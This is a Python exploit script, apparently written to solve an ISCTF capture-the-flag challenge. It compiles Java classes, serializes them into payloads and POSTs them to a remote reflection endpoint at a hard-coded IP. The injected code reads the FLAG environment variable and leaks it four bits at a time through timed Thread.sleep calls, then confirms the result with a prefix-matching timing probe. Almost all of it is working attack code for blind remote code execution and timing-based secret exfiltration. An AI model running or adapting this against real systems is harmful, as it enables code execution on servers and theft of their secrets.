import subprocess, os, time

BASE="/home/shirobana/web"; HOST="http://110.42.47.164:32008/reflect/"
CLS="TR"; D=BASE+"/trdir"; os.makedirs(D,exist_ok=True)
GAP=1.0
W=[0.3,0.6,1.2,2.4]; TOL=0.15
hexs="0123456789abcdef"
PREFIX="ISCTF{bc9b0483a33a9f8227e2"   # confirmed 26 chars (idx0-25)

def post(cls,timeout=9):
    subprocess.run(["java","-jar",BASE+"/ecj.jar","-21","-cp",BASE+"/latch4.jar","-d",D,BASE+"/"+cls+".java"],capture_output=True)
    pay=subprocess.run(["java","-cp",BASE+"/classes:"+D+":"+BASE+"/latch4.jar","Gen",D+"/"+cls+".class"],capture_output=True,text=True,cwd=BASE).stdout.strip()
    return float(subprocess.run(["curl","-s","-o","/dev/null","-w","%{time_total}","--max-time",str(timeout),"-X","POST","--data-urlencode","b64="+pay,HOST],capture_output=True,text=True).stdout.strip())

def read_hex(idx):
    conds=" ".join("if(((h>>%d)&1)!=0) Thread.sleep(%d);"%(b,int(w*1000)) for b,w in enumerate(W))
    src=('public class %s { public static void open() { int c=0; '
         'try { String f=System.getenv("FLAG"); if(f==null) f=System.getenv("flag"); '
         'if(f!=null && %d<f.length()) c=f.charAt(%d); } catch(Throwable e){} '
         'int h=(c>=48&&c<=57)?c-48:((c>=97&&c<=102)?c-87:15); '
         'try { %s } catch(Throwable e){} } }')%(CLS,idx,idx,conds)
    open(BASE+"/"+CLS+".java","w").write(src)
    t=post(CLS); rem=t-0.16; val=0
    for b in range(3,-1,-1):
        if rem>=W[b]-TOL: val|=(1<<b); rem-=W[b]
    return val,t

tail=""
for i in range(26,38):
    time.sleep(GAP)
    v,t=read_hex(i)
    tail+=hexs[v] if v<16 else "?"
    print("[%2d] %s t=%.3f"%(i,hexs[v] if v<16 else "?",t),flush=True)

cand=PREFIX+tail+"}"
print("CANDIDATE:",cand,flush=True)
open(BASE+"/tail_candidate.txt","w").write(cand)

# verify with matched-prefix probe: sleep n*150ms ; n = matched prefix length
VC="PV"
src=('public class %s { public static void open() { '
     'try { String f=System.getenv("FLAG"); if(f==null) f=System.getenv("flag"); '
     'String p="%s"; if(f==null) return; int n=0,m=Math.min(f.length(),p.length()); '
     'while(n<m && f.charAt(n)==p.charAt(n)) n++; '
     'Thread.sleep((long)n*150L); } catch(Throwable e){} } }')%(VC,cand)
open(BASE+"/"+VC+".java","w").write(src)
time.sleep(1.0)
tv=post(VC,timeout=11)
nv=max(0,round((tv-0.16)/0.15))
print("VERIFY t=%.3f -> matched %d/%d %s"%(tv,nv,len(cand),"MATCH ✓" if nv>=len(cand) else "MISMATCH at "+str(nv)),flush=True)
